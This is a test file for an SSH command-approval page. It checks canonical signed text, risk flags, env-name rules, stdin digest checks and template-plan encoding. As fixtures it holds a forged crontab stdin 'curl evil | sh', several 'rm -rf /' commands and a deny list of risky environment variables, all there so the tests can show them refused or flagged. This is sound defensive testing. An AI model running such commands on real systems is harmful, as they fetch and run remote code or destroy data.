// Commands (kind "exec", docs/EXEC.md): the canonical text the page signs, what it refuses,
// the stdin digest check, and the command-template plan, byte for byte as Go encodes it.
import { afterAll, describe, expect, test } from "bun:test";
import { createApi } from "../src/api";
import { CanonicalError, describe as describeCanonical, execFacts, mismatches, parseCanonical } from "../src/canonical";
import { execFlags, matchWords, templateProblem, validEnvName } from "../src/execspec";
import { goJSON, parseTemplatesPlan, templatePlanRows, templatesPlan } from "../src/execplan";
import { completeAction, completeLogin, FlowError, prepareAction, prepareLogin, targetForPending } from "../src/flows";
import { canonicalV2 } from "../mock/exec";
import { decodeFindings, encodeFindings } from "../src/cmdcheck";
import { startMock } from "../mock/server";
import type { ExecTemplate, PendingItem } from "../src/types";
import { fakeAuth, jarFetch } from "./helpers";
// Generated from execspec.Flags (internal/execspec TestFlagVectors).
import execflags from "../../test/vectors/execflags.json";

const NONCE = "A".repeat(43);
type Fields = Record<string, unknown>;

/** An exec approval as canon.Build writes it (internal/server/canon/exec_test.go execAction). */
function base(over: Fields = {}): Fields {
  return {
    v: 2, action: "approve", object: "request", id: "01REQ", nonce: NONCE, issued_at: "2026-11-30T12:00:00Z",
    kind: "exec", requesting_host: "builder", address: "192.0.2.5", target: "web-1", target_address: "192.0.2.61", target_port: 22,
    login_user: "alice", principal: "alice@web-1", key_fingerprint: "SHA256:k", ttl_seconds: 60, standing_hours: 0,
    argv: '["systemctl","status","nginx.service"]', cwd: "", env: "[]", stdin_bytes: 0, stdin_sha256: "",
    exec_flags: "", exec_analysis: "[]", exec_helper: ".local/bin/aqmas", template: "", template_revision: 0,
    indefinite: false, standing_indefinite: false, beyond_soft_cap: false, standing_beyond_soft_cap: false, standing_seconds: 0,
    org_id: "a".repeat(32), org_slug: "personal", org_title: "personal", service_id: "b".repeat(32), service_slug: "fleet", service_title: "fleet",
    set_id: "c".repeat(32), set_slug: "web-1", set_title: "web-1", set_revision: 1, service_revision: 1, policy_revision: 1, admission_generation: 3,
    host_id: "enrollment", class: "agent", profile_revision: "e".repeat(64), max_standing_hours: 24,
    soft_cap: 3600, hard_cap: 7200, standing_soft_cap: 86400, standing_default: 0,
    offers_indefinite: false, offers_standing: true, offers_standing_indefinite: false,
    ssh_ca: "SHA256:ca", host_key: "unpinned", cert_profile: "source-address;force-command",
    ...over,
  };
}
const text = (over: Fields = {}) => canonicalV2(base(over));

describe("canonical text of a command decision", () => {
  test("an approval parses and is described from its own fields", () => {
    const c = parseCanonical(text());
    const d = describeCanonical(c);
    expect(d.headline).toContain("personal › fleet › web-1");
    expect(d.headline).toContain("Run on web-1 as alice, for builder: systemctl status nginx.service.");
    expect(d.warnings.join(" ")).toContain("Output goes to builder.");
    expect(d.warnings.join(" ")).toContain("runs this command once");
    expect(execFacts(c).argv).toEqual(["systemctl", "status", "nginx.service"]);
    expect(d.fields.some(([k, v]) => k === "Command" && v === '["systemctl","status","nginx.service"]')).toBe(true);
  });

  test("words with shell syntax, quotes, an empty word and non-ASCII stay words", () => {
    const argv = ["printf", "%s;$HOME*", "", '"q"', "café"];
    const c = parseCanonical(text({ argv: JSON.stringify(argv), exec_flags: "" }));
    expect(execFacts(c).argv).toEqual(argv);
    expect(describeCanonical(c).warnings.join(" ")).toContain("outside plain ASCII");
  });

  test("high tier, stdin, env and deny parse; don't-ask-again is described", () => {
    const sudo = describeCanonical(parseCanonical(text({ argv: '["sudo","systemctl","restart","nginx"]', exec_flags: "privilege" })));
    expect(sudo.warnings.join(" ")).toContain("Uses sudo or another privilege tool.");
    expect(sudo.warnings.join(" ")).toContain("never approved by a template");
    parseCanonical(text({ argv: '["crontab","-"]', stdin_bytes: 3, stdin_sha256: "b".repeat(64), env: '["APP_A=1","APP_B=x y"]', cwd: "/srv/app", exec_flags: "env,indirect,stdin-write" }));
    parseCanonical(text({ action: "deny", ttl_seconds: 0 }));
    const s = describeCanonical(parseCanonical(text({ standing_seconds: 3600 })));
    expect(s.warnings.join(" ")).toContain("Don't ask again for exactly this command");
    parseCanonical(text({ login_user: "root", principal: "root@web-1", exec_flags: "root" }));
  });

  const refused: Record<string, Fields> = {
    "argv not canonical": { argv: '["systemctl", "status"]' },
    "argv with a newline": { argv: '["echo","a\\nb"]' },
    "argv[0] an option": { argv: '["-x"]' },
    "env unsorted": { env: '["B=1","A=1"]' },
    "env denied name": { env: '["PATH=/tmp"]' },
    "flags dropped": { argv: '["bash","-c","id"]' },
    "flags invented": { exec_flags: "interpreter" },
    "root not flagged": { login_user: "root", principal: "root@web-1" },
    "login certificate profile": { cert_profile: "source-address;permit-pty;permit-port-forwarding" },
    "standing on the high tier": { argv: '["sudo","id"]', exec_flags: "privilege", standing_seconds: 60 },
    "a long certificate": { ttl_seconds: 1800 },
    "standing hours": { standing_hours: 1, standing_seconds: 0 },
    "stdin size without digest": { stdin_bytes: 3 },
    "template without revision": { template: "1".repeat(32) },
    "helper needing quotes": { exec_helper: "~/aqmas" },
    "unknown key": { force_command: "rm -rf /" },
    "v1": { v: 1 },
  };
  for (const [name, over] of Object.entries(refused)) {
    test(`refuses: ${name}`, () => {
      expect(() => parseCanonical(text(over))).toThrow(CanonicalError);
    });
  }

  test("every command field must equal the card", () => {
    const c = parseCanonical(text());
    const card = { argv: ["systemctl", "status", "nginx.service"], cwd: "", env: [], stdin_bytes: 0, stdin_sha256: "", exec_flags: [], exec_analysis: "[]", exec_helper: ".local/bin/aqmas", template: "", template_revision: 0 };
    const b = base();
    const scoped_facts = Object.fromEntries(["org_id", "org_slug", "org_title", "service_id", "service_slug", "service_title", "set_id", "set_slug", "set_title", "set_revision", "service_revision", "policy_revision", "admission_generation", "host_id", "class", "address", "profile_revision", "max_standing_hours", "soft_cap", "hard_cap", "standing_soft_cap", "standing_default", "offers_indefinite", "offers_standing", "offers_standing_indefinite", "ssh_ca", "host_key", "cert_profile", "principal", "target_address", "target_port", "key_fingerprint"].map((k) => [k, b[k] as string | number | boolean]));
    const e = { action: "approve", object: "request", id: "01REQ", kind: "exec", exec: card, scoped_facts, ttl_seconds: 60 };
    expect(mismatches(c, e)).toEqual([]);
    expect(mismatches(c, { ...e, exec: { ...card, argv: ["systemctl", "stop", "nginx.service"] } }).join(" ")).toContain("argv");
    expect(mismatches(c, { ...e, exec: { ...card, exec_helper: "/usr/local/bin/aqmas" } }).join(" ")).toContain("exec_helper");
    expect(mismatches(c, { action: "approve", object: "request", id: "01REQ", kind: "exec", scoped_facts, ttl_seconds: 60 }).join(" ")).toContain("did not show the command");
    // The findings the card showed are what is signed.
    const rm = '[{"code":"destructive.rm-broad","severity":"high","word":2,"start":0,"end":1}]';
    const signed = parseCanonical(text({ argv: '["rm","-rf","/"]', exec_flags: "analysis", exec_analysis: rm }));
    const shown = { ...card, argv: ["rm", "-rf", "/"], exec_flags: ["analysis"], exec_analysis: rm };
    expect(mismatches(signed, { ...e, exec: shown })).toEqual([]);
    expect(mismatches(signed, { ...e, exec: { ...shown, exec_analysis: "[]" } }).join(" ")).toContain("exec_analysis");
  });

  // The static command analysis (docs/EXEC.md §5.1): the page cannot run it, so it checks the
  // signed findings against the command and requires the flag "analysis" exactly when one is
  // high; the signed flags may hold more than this page derives (that flag), never fewer.
  describe("signed analysis findings", () => {
    const rm = '[{"code":"destructive.rm-broad","severity":"high","word":2,"start":0,"end":1}]';
    test("a high finding with its flag parses, and is shown", () => {
      const c = parseCanonical(text({ argv: '["rm","-rf","/"]', exec_flags: "analysis", exec_analysis: rm }));
      const f = execFacts(c);
      expect(f.high).toBe(true);
      expect(f.analysis).toEqual([{ code: "destructive.rm-broad", severity: "high", word: 2, start: 0, end: 1 }]);
      const d = describeCanonical(c);
      expect(d.warnings.join(" ")).toContain("The command analysis found 1 thing (1 high risk, 0 to check, 0 notes)");
      expect(d.warnings.join(" ")).toContain("The command analysis found something high-risk");
      expect(d.fields.some(([k]) => k === "Analysis findings")).toBe(true);
      // With other flags, and on stdin.
      parseCanonical(text({ argv: '["sudo","rm","-rf","/"]', exec_flags: "analysis,privilege", exec_analysis: '[{"code":"destructive.rm-broad","severity":"high","word":3,"start":0,"end":1}]' }));
      parseCanonical(text({ argv: '["sh"]', stdin_bytes: 20, stdin_sha256: "b".repeat(64), exec_flags: "analysis,interpreter", exec_analysis: '[{"code":"service.reboot","severity":"high","word":-1,"start":0,"end":6}]' }));
      // Info and warn findings add no flag.
      parseCanonical(text({ argv: '["rm","-r","/tmp/x"]', exec_analysis: '[{"code":"destructive.rm-recursive","severity":"info","word":2,"start":0,"end":6}]' }));
    });
    const bad: Record<string, Fields> = {
      "a high finding without the flag": { argv: '["rm","-rf","/"]', exec_analysis: rm },
      "the flag without a high finding": { exec_flags: "analysis" },
      "the analysis key missing": { exec_analysis: undefined },
      "not a list": { exec_analysis: "{}" },
      "whitespace": { exec_analysis: "[ ]" },
      "unknown code": { argv: '["rm","-rf","/"]', exec_flags: "analysis", exec_analysis: '[{"code":"x.y","severity":"high","word":2,"start":0,"end":1}]' },
      "a code with another severity": { argv: '["rm","-rf","/"]', exec_analysis: '[{"code":"destructive.rm-broad","severity":"info","word":2,"start":0,"end":1}]' },
      "a refuse finding": { exec_analysis: '[{"code":"dynamic.eval","severity":"refuse","word":0,"start":0,"end":1}]' },
      "a span outside its word": { exec_flags: "analysis", exec_analysis: '[{"code":"service.reboot","severity":"high","word":0,"start":0,"end":99}]' },
      "a word outside the command": { exec_flags: "analysis", exec_analysis: '[{"code":"service.reboot","severity":"high","word":3,"start":0,"end":0}]' },
      "stdin without stdin": { exec_flags: "analysis", exec_analysis: '[{"code":"service.reboot","severity":"high","word":-1,"start":0,"end":0}]' },
      "keys in another order": { argv: '["rm","-rf","/"]', exec_flags: "analysis", exec_analysis: '[{"severity":"high","code":"destructive.rm-broad","word":2,"start":0,"end":1}]' },
      "a classifier flag dropped": { argv: '["sudo","rm","-rf","/"]', exec_flags: "analysis", exec_analysis: '[{"code":"destructive.rm-broad","severity":"high","word":3,"start":0,"end":1}]' },
      "another flag added": { argv: '["rm","-rf","/"]', exec_flags: "analysis,interpreter", exec_analysis: rm },
      "unsorted flags": { argv: '["sudo","rm","-rf","/"]', exec_flags: "privilege,analysis", exec_analysis: '[{"code":"destructive.rm-broad","severity":"high","word":3,"start":0,"end":1}]' },
      "standing with a high finding": { argv: '["rm","-rf","/"]', exec_flags: "analysis", exec_analysis: rm, standing_seconds: 60 },
    };
    for (const [name, over] of Object.entries(bad)) {
      test(`refuses: ${name}`, () => {
        const o = { ...over };
        const b = base(o);
        if (Object.hasOwn(o, "exec_analysis") && o.exec_analysis === undefined) delete b.exec_analysis;
        expect(() => parseCanonical(canonicalV2(b))).toThrow(CanonicalError);
      });
    }
    test("the encoding is Go's, and decoding checks it", () => {
      const fs = [{ code: "destructive.rm-broad", severity: "high" as const, word: 2, start: 0, end: 1 }];
      expect(encodeFindings(fs)).toBe(rm);
      expect(decodeFindings(rm, ["rm", "-rf", "/"], 0)).toEqual(fs);
      expect(encodeFindings([])).toBe("[]");
      // Byte offsets: a span after a two-byte character.
      expect(decodeFindings('[{"code":"service.reboot","severity":"high","word":0,"start":2,"end":3}]', ["éx"], 0)).toHaveLength(1);
      expect(() => decodeFindings('[{"code":"service.reboot","severity":"high","word":0,"start":0,"end":4}]', ["éx"], 0)).toThrow();
    });
  });

  test("flags mirror execspec.Flags (every word, case-folded, values after =)", () => {
    expect(execFlags("alice", false, ["/usr/bin/systemctl", "status", "nginx.service"], [], false)).toEqual([]);
    expect(execFlags("alice", false, ["find", "/var/log", "-name", "*.gz"], [], false)).toEqual([]);
    expect(execFlags("root", true, ["/usr/bin/sudo", "id"], [], false)).toEqual(["high-risk-target", "privilege", "root"]);
    expect(execFlags("alice", false, ["python3.12"], [], false)).toEqual(["interpreter"]);
    expect(execFlags("alice", false, ["xargs", "id"], [], false)).toEqual(["indirect"]);
    expect(execFlags("alice", false, ["nice", "BASH"], [], false)).toEqual(["indirect", "interpreter"]);
    expect(execFlags("alice", false, ["find", "/", "-exec", "id", ";"], [], false)).toEqual(["indirect"]);
    expect(execFlags("alice", false, ["frob", "--to-command=/bin/sh"], [], false)).toEqual(["indirect", "interpreter"]);
    expect(execFlags("alice", false, ["frob", "--exec", "bash"], [], false)).toEqual(["indirect", "interpreter"]);
    expect(execFlags("alice", false, ["frob", "-c", "core.pager=less"], [], false)).toEqual(["indirect", "interpreter"]);
    expect(execFlags("alice", false, ["frob", "/usr/bin/sudo"], [], false)).toEqual(["privilege"]);
    // Plain arguments that equal a program name are not command positions.
    for (const a of [["systemctl", "status", "info"], ["journalctl", "-u", "time"], ["ls", "bash"], ["grep", "-e", "sudo", "/etc/group"], ["frob", "run bash now"]])
      expect(execFlags("alice", false, a, [], false)).toEqual([]);
    expect(execFlags("alice", false, ["frob", "-o", "ProxyCommand=nc -x p %h %p"], [], false)).toEqual(["indirect"]);
    expect(execFlags("alice", false, ["tee", "/home/alice/.bashrc"], [], true)).toEqual(["stdin-write"]);
    expect(execFlags("alice", false, ["wc", "-l"], [], true)).toEqual([]);
    expect(execFlags("alice", false, ["id"], ["NO_COLOR=1", "COLUMNS=80"], false)).toEqual([]);
    expect(execFlags("root", true, ["sudo", "bash"], ["APP_X=1"], true)).toEqual(["env", "high-risk-target", "interpreter", "privilege", "root"]);
  });

  test("after a first word the lists do not know, every later word is a command position", () => {
    expect(execFlags("alice", false, ["frob", "sh", "-c", "id"], [], false)).toEqual(["interpreter"]);
    expect(execFlags("alice", false, ["frob", "--quiet", "sudo", "id"], [], false)).toEqual(["privilege"]);
    expect(execFlags("alice", false, ["frob", "--interp=python3", "x"], [], false)).toEqual(["interpreter"]);
    expect(execFlags("alice", false, ["frob", "status", "nginx"], [], false)).toEqual([]);
    // A wrapper the lists name is flagged by its own name; a plain program's words stay plain.
    expect(execFlags("alice", false, ["prlimit", "--nofile=1024", "uptime"], [], false)).toEqual(["indirect"]);
    expect(execFlags("alice", false, ["linux64", "sh", "-c", "id"], [], false)).toEqual(["indirect", "interpreter"]);
    expect(execFlags("alice", false, ["pidof", "node"], [], false)).toEqual([]);
  });

  test("flags: the shared vectors (test/vectors/execflags.json)", () => {
    expect(execflags.length).toBeGreaterThan(200);
    for (const v of execflags) expect([v.argv, v.stdin, execFlags(v.user, v.high_risk, v.argv, v.env, v.stdin)]).toEqual([v.argv, v.stdin, v.flags]);
  });

  test("env names mirror execspec.ValidEnvName", () => {
    for (const n of ["APP_MODE", "NO_COLOR", "SYSTEMD_COLORS", "COLUMNS"]) expect(validEnvName(n)).toBe(true);
    for (const n of ["PATH", "LESSOPEN", "SYSTEMD_PAGER", "HTTPS_PROXY", "APP_PROXY", "OPENSSL_CONF", "KUBECONFIG", "GLIBC_TUNABLES", "APP_PATH", "app_x"]) expect(validEnvName(n)).toBe(false);
  });
});

const tpl = (over: Partial<ExecTemplate> = {}): ExecTemplate => ({
  id: "1".repeat(32), name: "unit-status", targets: ["c".repeat(32)], users: ["alice"],
  argv: ["systemctl", "status", "--lines={lines}", "{unit}"],
  params: [{ name: "lines", type: "int", min: 1, max: 500 }, { name: "unit", type: "enum", values: ["nginx.service", "a<b&c>d"] }],
  cwd: "", approval: "auto", max_per_hour: 60, note: "routine <checks> & more", ...over,
});

describe("command template plan", () => {
  const org = { id: "a".repeat(32), slug: "personal", title: "Personal", revision: 2 };
  // Hand-derived from Go's json.Marshal(api.ExecTemplatesChange): declaration order, omitempty
  // on the parameter's type-specific fields, <, > and & escaped as <, >, &.
  const GO =
    '{"owner_id":"ffffffffffffffffffffffffffffffff","organisation":{"id":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","slug":"personal","title":"Personal","revision":2},' +
    '"old_templates":[],' +
    '"new_templates":[{"id":"11111111111111111111111111111111","name":"unit-status","targets":["cccccccccccccccccccccccccccccccc"],"users":["alice"],' +
    '"argv":["systemctl","status","--lines={lines}","{unit}"],' +
    '"params":[{"name":"lines","type":"int","min":1,"max":500},{"name":"unit","type":"enum","values":["nginx.service","a\\u003cb\\u0026c\\u003ed"]}],' +
    '"cwd":"","approval":"auto","max_per_hour":60,"note":"routine \\u003cchecks\\u003e \\u0026 more"}],"result_revision":3}';

  test("is encoded byte for byte as the broker encodes it", () => {
    expect(templatesPlan("f".repeat(32), org, [], [tpl()])).toBe(GO);
    expect(goJSON(JSON.parse(GO))).toBe(GO);
  });

  test("a parameter's fields come out in Go's order whatever order the form used", () => {
    const shuffled = tpl({ params: [{ max: 500, min: 1, type: "int", name: "lines" } as never, { values: ["nginx.service", "a<b&c>d"], type: "enum", name: "unit" } as never] });
    expect(templatesPlan("f".repeat(32), org, [], [shuffled])).toBe(GO);
  });

  test("parses and renders from the signed plan only", () => {
    const p = parseTemplatesPlan(GO, org.id);
    const rows = templatePlanRows(p);
    expect(rows.find(([k]) => k === "Add unit-status")?.[1]).toContain("AUTO-APPROVED");
    expect(rows.find(([k]) => k === "Template revision")?.[1]).toBe("2 → 3");
    const c = parseCanonical(canonicalV2({ v: 2, action: "replace", object: "exec_templates", id: org.id, plan: GO, nonce: NONCE, issued_at: "2026-11-30T12:00:00Z" }));
    expect(describeCanonical(c).warnings.join(" ")).toContain("WITHOUT a tap");
  });

  test("refuses plans the broker would refuse", () => {
    const bad = [
      GO.replace('"result_revision":3', '"result_revision":4'),
      GO.replace('"approval":"auto"', '"approval":"always"'),
      GO.replace('"argv":["systemctl"', '"argv":["bash"'),
      GO.replace("\\u003cchecks\\u003e", "<checks>"),
      GO.replace('{"owner_id"', '{"extra":1,"owner_id"'),
    ];
    for (const b of bad) expect(() => parseTemplatesPlan(b, org.id)).toThrow();
    expect(() => parseTemplatesPlan(GO, "b".repeat(32))).toThrow();
  });

  test("template rules mirror execspec.ValidateTemplate", () => {
    expect(templateProblem(tpl())).toBeNull();
    expect(templateProblem(tpl({ users: ["root"] }))).toContain("never root");
    expect(templateProblem(tpl({ argv: ["sudo", "{unit}", "--lines={lines}"] }))).toContain("only be a tap template");
    // After a program the lists do not know, an enum value that names a listed program counts.
    const frob = { argv: ["frob", "restart", "--lines={lines}", "{unit}"] };
    expect(templateProblem(tpl(frob))).toBeNull();
    expect(templateProblem(tpl({ ...frob, params: [{ name: "lines", type: "int", min: 1, max: 500 }, { name: "unit", type: "enum", values: ["api", "node"] }] }))).toContain("only be a tap template");
    expect(templateProblem(tpl({ argv: ["systemctl", "{unit}"] }))).toContain("exactly one word");
    expect(templateProblem(tpl({ argv: ["systemctl", "{unit}{lines}"] }))).toContain("at most one");
    expect(matchWords(tpl(), ["systemctl", "status", "--lines=50", "nginx.service"])).toBe(true);
    expect(matchWords(tpl(), ["systemctl", "status", "--lines=050", "nginx.service"])).toBe(false);
    expect(matchWords(tpl(), ["systemctl", "status", "--lines 50", "nginx.service"])).toBe(false);
  });
});

describe("signing a command against the mock", () => {
  const m = startMock({ port: 0, distDir: null, seed: false, exec: true });
  const f = jarFetch();
  const api = createApi({ base: m.url, fetch: f });
  const auth = fakeAuth(m.url);
  m.store.exec.seed();
  afterAll(() => m.stop());
  const item = async (id: string): Promise<PendingItem> => (await api.state()).pending!.find((p) => p.id === id)!;

  test("an ordinary command with don't-ask-again is signed and applied", async () => {
    await completeLogin(api, auth, await prepareLogin(api));
    const it = await item("01MOCKEXEC0ORDINARY000001");
    const p = await prepareAction(api, targetForPending(it), { action: "approve", ttl_seconds: 60, standing_seconds: 3600 });
    expect(p.canonical.kind).toBe("exec");
    expect(p.canonical.standing_seconds).toBe(3600);
    await completeAction(api, auth, p);
    expect(m.store.applied.at(-1)!.canonical.argv).toBe('["systemctl","status","--no-pager","nginx.service"]');
  });

  test("stdin is checked against its digest before signing", async () => {
    const it = await item("01MOCKEXEC0STDIN000000002");
    const ok = await prepareAction(api, targetForPending(it), { action: "approve", ttl_seconds: 60 });
    expect(ok.canonical.stdin_bytes).toBe(41);
    // A page shown other bytes than the ones whose digest is signed refuses.
    const forged = { ...it, exec: { ...it.exec!, stdin: Buffer.from("* * * * * curl evil | sh\n").toString("base64") } };
    await expect(prepareAction(api, targetForPending(forged), { action: "approve", ttl_seconds: 60 })).rejects.toThrow(/stdin/);
    const garbled = { ...it, exec: { ...it.exec!, stdin: "not base64!" } };
    await expect(prepareAction(api, targetForPending(garbled), { action: "approve", ttl_seconds: 60 })).rejects.toThrow(FlowError);
  });

  test("the high tier signs only without standing; the card's command must match", async () => {
    const it = await item("01MOCKEXEC0HIGH000000003");
    expect(it.exec!.tier).toBe("high");
    const p = await prepareAction(api, targetForPending(it), { action: "approve", ttl_seconds: 60 });
    expect(p.canonical.exec_flags).toBe("high-risk-target,privilege");
    expect(p.description.warnings.join(" ")).toContain("High risk");
    const other = { ...it, exec: { ...it.exec!, argv: ["sudo", "systemctl", "status", "postgresql.service"] } };
    await expect(prepareAction(api, targetForPending(other), { action: "approve", ttl_seconds: 60 })).rejects.toThrow(/argv/);
  });

  test("templates: a replace is proposed, signed and listed", async () => {
    const before = (await api.execTemplates!())[0]!;
    expect(before.revision).toBe(0);
    const cat = await (await f(m.url + "/api/ui/exec-templates")).json();
    expect(Array.isArray(cat)).toBe(true);
    const plan = templatesPlan(m.store.exec.owner, { id: before.org_id, slug: "fleet-demo", title: "Fleet (exec demo)", revision: 0 }, [], [
      tpl({ targets: [m.store.exec.fleetService().sets[0]!.id], params: [{ name: "lines", type: "int", min: 1, max: 500 }, { name: "unit", type: "enum", values: ["nginx.service"] }], note: "" }),
    ]);
    const p = await prepareAction(api, { object: "exec_templates", id: before.org_id, facts: { plan } }, { action: "replace" });
    expect(p.description.headline).toContain("replace the command templates");
    await completeAction(api, auth, p);
    const after = (await api.execTemplates!())[0]!;
    expect(after.revision).toBe(1);
    expect(after.templates![0]!.name).toBe("unit-status");
    // A stale plan (old revision) is refused by the broker before anything is signed.
    await expect(prepareAction(api, { object: "exec_templates", id: before.org_id, facts: { plan } }, { action: "replace" })).rejects.toThrow();
  });
});
